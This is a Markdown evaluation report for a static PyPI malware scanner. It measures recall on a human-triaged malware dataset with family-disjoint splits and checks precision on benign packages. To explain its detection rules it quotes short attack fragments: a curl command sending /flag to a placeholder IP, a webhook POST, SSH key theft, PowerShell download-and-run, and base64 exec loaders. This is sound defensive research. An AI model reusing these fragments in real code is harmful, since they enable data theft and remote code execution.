# Recall on real PyPI malware

[FINDINGS.md](FINDINGS.md) measures how often pypi-audit is wrong about **benign** packages.
This file measures how often it **misses real malware**. Until now, recall had only been checked
against canaries written for this repo, which shows that a rule fires on the shape it was written
for and says nothing about what attackers actually publish.

## Method

1. **Source.** [DataDog/malicious-software-packages-dataset](https://github.com/DataDog/malicious-software-packages-dataset)
   (Apache-2.0), `samples/pypi/`: 2,532 samples of 1,834 packages, every one triaged by a human
   at Datadog. Each sample is a ZipCrypto archive (password `infected`) of the extracted sdist or
   wheel.
2. **Sample.** One sample per package (random version), **1,000 packages** stratified by
   discovery year (2022: 138, 2023: 529, 2024: 214, 2025: 66, 2026: 53), `random.Random(5)`.
   That gives 990 malicious-intent packages and 10 compromised releases of real libraries.
3. **Static only.** Each archive is decrypted **in memory** by the stdlib `zipfile` inside its own
   `python3 -I` subprocess (300 s timeout). Nothing is extracted to disk, installed, imported,
   built or run. The scanner reads the tree through the new `audit_tree()` entry point, the same
   code path `pypi_audit.py <dir>` uses for an extracted sdist or wheel (wrapper directories are
   stripped, `*.dist-info` marks a wheel, a root `setup.py` / `pyproject.toml` marks an sdist).
   No sample content is committed. [`recall_manifest.json`](recall_manifest.json) lists
   package, version, dataset path, archive sha256, dedupe hash, family, split and the verdict
   before and after.
4. **Dedupe.** Malware comes in clone waves: hundreds of near-identical typosquats from one kit.
   The dedupe key is the sha256 of all code files, with the package name, version-like numbers and
   whitespace normalised. The 1,000 samples collapse to **518 distinct payloads** (521 with the new loader, which reads oversized `setup.py` files). Raw and
   deduplicated numbers are both reported. The deduplicated ones are the honest measure.
5. **Family-disjoint split.** Families are the union of samples that share a dedupe hash or a
   *skeleton* hash (the code with every string literal blanked, which catches the same kit with
   different webhooks). There are 318 families, and the largest has 291 samples (one 2022-23
   stealer wave). Families in sha256 order fill a **tune** split up to 60% of the deduplicated
   payloads (176 families, 730 samples, 311 distinct). The rest is **held-out** (142 families,
   270 samples, 207 distinct). No package and no family appears in both splits.
6. **Tune, freeze, test once.** Rules were changed while looking only at tune-split misses.
   Precision was re-checked on benign packages after every change (see below). The rules were
   frozen and pushed in commit `45095b5` **before** the held-out split was scanned. It was
   scanned exactly once.

Severity counts at the package level: a sample is detected at HIGH+ if `pypi_audit` would exit
2 on it (CI fails), and at MEDIUM+ if it reports anything scored.

`scripts/recall_bench.py` reproduces the selection, the scan, the split and the report.

## Headline

| | Tune, raw (730) | Tune, dedup (311) | **Held-out, raw (270)** | **Held-out, dedup (207-210)** |
| --- | --- | --- | --- | --- |
| Before (v0.1.0 rules, v0.2.0 loader), HIGH+ | 521 (71.4%) | 145 (46.6%) | 151 (55.9%) | 112 / 207 (54.1%) |
| Before, MEDIUM+ | 547 (74.9%) | 163 (52.4%) | 175 (64.8%) | 132 / 207 (63.8%) |
| **After (frozen `45095b5`), HIGH+** | 662 (90.7%) | 269 (86.5%) | **207 (76.7%)** | **159 / 210 (75.7%)** |
| After, MEDIUM+ | 665 (91.1%) | 272 (87.5%) | 210 (77.8%) | 162 / 210 (77.1%) |

**The held-out number to quote is 75.7% of distinct payloads at HIGH+, up from 54.1%.** The
tune split went from 46.6% to 86.5%, and the 11-point gap between the splits is overfitting to
what we looked at. (The held-out dedup count moves from 207 to 210 because the new loader reads
oversized `setup.py` files the old one skipped, which changes three dedupe hashes.)

"Before" uses the old rules with the new tree loader. Run as shipped, v0.1.0 could not see the
`setup.py` of an extracted sdist sitting under a wrapper directory, so its real number was lower.

By discovery year, held-out (raw samples, HIGH+ before → after): 2022 15 → 22 of 44,
2023 72 → 89 of 95, 2024 23 → 50 of 66, 2025 29 → 31 of 39, 2026 12 → 15 of 26. Compromised
releases: 3 of 4 before and after (the miss is described below).

### Selection bias, and GuardDog

The dataset README says most samples were found by [GuardDog](https://github.com/DataDog/guarddog).
So it over-represents what GuardDog's rules catch, and a GuardDog recall figure on it would be
inflated by construction. We did **not** run GuardDog: it needs semgrep, and installing it was
neither quick nor isolatable on this machine. We know of no published per-sample recall figure
for GuardDog on this dataset to compare against, so **there is no GuardDog comparison here**. If
you run one, use the same family-disjoint split and dedupe, and expect GuardDog to have the
home advantage.

## What the tune-split misses were, and what changed

The tune misses (166 distinct payloads before) fell into these classes. Each one led to a rule,
and each new rule has an inert canary in `tests/fixtures/` (`mal-*`) and, where there was a
plausible benign look-alike, a control (`ok-*`).

| Miss class (tune) | What the malware did | New / changed rule |
| --- | --- | --- |
| Obfuscator kits (BlankOBF, Hyperion, Vare) | `_____=eval("\x65\x76\141\154")`, `__obfuscator__ = 'Hyperion'`, `# Obfuscated with BlankOBF` | `obfuscator` banners (matched in comments too); `eval` / `exec` / `getattr` of an escaped name → `obfuscated_exec` |
| Aliased base64 loaders | `import base64 as b;exec(b.b64decode('…'))` (the xolo* wave) | `obfuscated_exec` accepts `module.alias.` before the decoder |
| Payload only visible after decoding (W4SP layers, the litellm 1.82.7 `b64_payload`) | base64 → zlib → base64 → source, or a decoded file run with `sys.executable` | **Static layer peeling**: base64 / hex literals of 200+ chars, plus zlib / lzma / bz2 / gzip and reversed strings, are decoded (never executed or unmarshalled). Decoded Python is scanned as its own layer, and binary layers are reduced to their printable strings. Python source in a decoded layer, with an exec or process sink in the file → `obfuscated_exec` |
| Dependency-confusion / recon beacons (99.x.x internal names, OAST probes) | host name and user name sent home from `setup.py` or at import | `recon_beacon` (host AND user, plus a network call, in code that runs on its own) |
| `install` / `develop` overrides that phone home | `cmdclass={'install': X}` and `requests.get(...)` | `install_hook_network` (HIGH, unless the file unpacks a downloaded archive, which is a build-dependency fetch and stays MEDIUM `install_network`) |
| Shell network tools in `setup.py` | `os.system('curl -F a=@/flag <ip>:<port>')` | `install_shell_net` |
| Droppers without `chmod` | `/tmp/*.pyz` fetched and run with `python3` (2026 compromised releases), `os.startfile`, `start x.exe`, `curl … -o f && start f`, hidden PowerShell `DownloadFile` + `Start-Process` | `dropper` (download + save + launch within 20 lines, HIGH when it runs on its own), PowerShell / one-liner forms of `download_execute` |
| Stage-two loaders split over lines | `body = requests.get(u).text` … `exec(body)`; `curl` output fed to `node -e` | `download_execute` combinations |
| Executables in source | 22 MB `setup.py` writing `b'MZ\x90…'` to `%TEMP%` and running it; `setup.py` running a shipped `bot.exe` | `embedded_executable`, `install_runs_binary`; `setup.py` over 1.5 MB is now read (clipped) instead of skipped |
| Hidden in `__init__` behind a function | `def _ping(): …` + `_ping()` at module level | The import-time model follows module-level calls into function bodies (3 levels), and follows functions `setup.py` imports from local modules and calls |
| Credential theft at import | `.ssh/id_rsa`, `.bash_history` read and POSTed from a function called at import | credential read + send, both import / install time → `credential_exfil` |
| Aliased HTTP clients | `import os, platform, requests as _req` … `_req.post("https://webhook.site/…")` | `network` resolves `import requests as X` |
| Telegram collectors | hard-coded `<digits>:AA…` bot token + `api.telegram.org` | `exfil_host` (hard-coded Telegram bot) |
| "Checksummed" droppers | `import hashlib` used as a keystream, not to verify | a checksum now has to be a digest **compared** with something (or a named checksum) |

## What it still misses

The remaining held-out misses (51 distinct payloads), grouped by a file-feature heuristic and
spot-checked by hand, so the boundaries between classes are approximate:

| Held-out miss class | Distinct payloads | Example shape |
| --- | --- | --- |
| Install-time code doing something no rule models | 23 | `git clone` of a stealer repo into the Windows Startup folder, local-only recon written to a file, proof-of-concept file writes, payloads left commented out |
| Payload in runtime package code | 16 | Typosquat clones of real libraries with the theft buried in a function the victim calls. The compromised **ultralytics 8.3.41** release is here: the download helper (`safe_download` / `safe_run`) lives in one module and is called from another with `/tmp/ultralytics_runner`, which is cross-file data flow |
| No payload in the sample's code | 9 | `setup.py` stubs whose only malicious part is `install_requires` on another malicious package, payloads in non-code data files |
| Custom obfuscation not statically decoded | 3 | `eval(compile(<xor-decoded var>, '<string>', 'exec'))`, hex keystreams |

Post-freeze change (loader only, disclosed): `0bbdffe` stops stripping wrapper directories
at the distribution root (`setup.py` / `pyproject.toml` / `PKG-INFO` / `*.dist-info`). Before
that commit, a local tree with no such root lost its in-package paths, which broke test-directory
demotion in the CLI. Samples whose tree has a distribution root are unaffected. The recall
numbers above were measured before it, and the samples have since been deleted.

Known weakness found after the freeze, not fixed, so the held-out number stays clean: a file
whose text matches **no** signature at all skips the combination rules. One tune sample
(`chr()`-array strings appended to `~/.profile` from an install override) is missed because of
this.

pypi-audit doesn't score names, maintainers or metadata, and a typosquat with an inert stub is
invisible to it by design. Pair it with a metadata check.

## Precision did not pay for this

Every rule change was re-checked on benign packages, using the FINDINGS.md method (latest sdist
and wheel from PyPI, read into memory, build-time code of the sdist plus the whole wheel). The
corpora were **re-fetched** for this run (2026-11-27/28), so package versions are newer than in
FINDINGS.md, and the old and new engines were run on the same bytes:

- **Calibration set** (1,376): the original top 1,200 plus the 176 sdist-only / `.pth`-shipping
  packages from ranks 2,001-5,000, with the extras fetched first.
- **Fresh benign held-out** (767): ranks 2,001-2,800 minus every package already used in
  calibration or in the original held-out. It was never looked at while tuning.

Both engines were run on the same fetched bytes. "Before" is the v0.1.0 engine (`e7332ec`), and
"after" is the frozen engine (`45095b5`). Later commits change only the local-directory loader,
not the PyPI path:

| Benign set | Packages | HIGH+ before | **HIGH+ after** | MEDIUM before → after |
| --- | --- | --- | --- | --- |
| Calibration: top 1,200 | 1,199 (1 fetch error: a 434 MB sdist-only package over the cap) | 0 | **0** | 3 → 4 |
| Calibration: extras (sdist-only / `.pth`) | 176 | 0 | **0** | 3 → 3 |
| **Fresh held-out** (ranks 2,001-2,800, never used before) | 767 | 1 | **1 (0.13%)** | 2 → 3 |

**No HIGH+ regression on 2,142 benign packages.** The new MEDIUMs are two runtime
download-and-launch paths (a browser-automation driver installer and a cloud CLI's extension
installer). Both are `dropper` at MEDIUM, because the code runs only when called.

The one fresh held-out HIGH+ is **not** new. Both engines flag it: an LLM red-teaming framework
ships shell-injection attack *templates* (`rm -rf /` inside prompt strings under
`red_team/.../shell_injection/template.py`), and the pre-existing `destructive` rule fires on
them. It is reported here unfixed. Fixing it after looking at the held-out would spend that held-out.

During tuning, two precision regressions were caught on this corpus and fixed before the freeze:
a database driver's `setup.py` that downloads and unpacks its client library from an `install`
override (now MEDIUM `install_network`, as before), and a `module_utils` HTTP helper where
`class X(HTTPSConnection)` counted as a network call and `os.uname()` counted as recon (recon
now needs a host name **and** a user name, and class bases are not calls). Separately, a
coordinator-reported false positive: 20 local evaluation-harness files build
`python -c "exec(base64.b64decode('{code_b64}'))"` **templates** for code the caller supplies.
A decoder whose argument is a format placeholder inside a string literal is now INFO
(`ok-launcher-template` control), and all 20 files scan SAFE.


## Reproduce

```bash
git clone --filter=blob:none --sparse https://github.com/DataDog/malicious-software-packages-dataset ds
git -C ds ls-tree -r --name-only HEAD samples/pypi/ > tree.txt
python3 scripts/recall_bench.py --select tree.txt 1000 > selected.txt
sed 's#^#/#' selected.txt | git -C ds sparse-checkout set --no-cone --stdin
python3 scripts/recall_bench.py --scan . ds selected.txt out.jsonl 3
python3 scripts/recall_bench.py --split out.jsonl > split.json
python3 scripts/recall_bench.py --report out.jsonl split.json
```

Scan date 2026-11-27, dataset `main` as of that day. Delete the samples when you are done. They
are live malware.
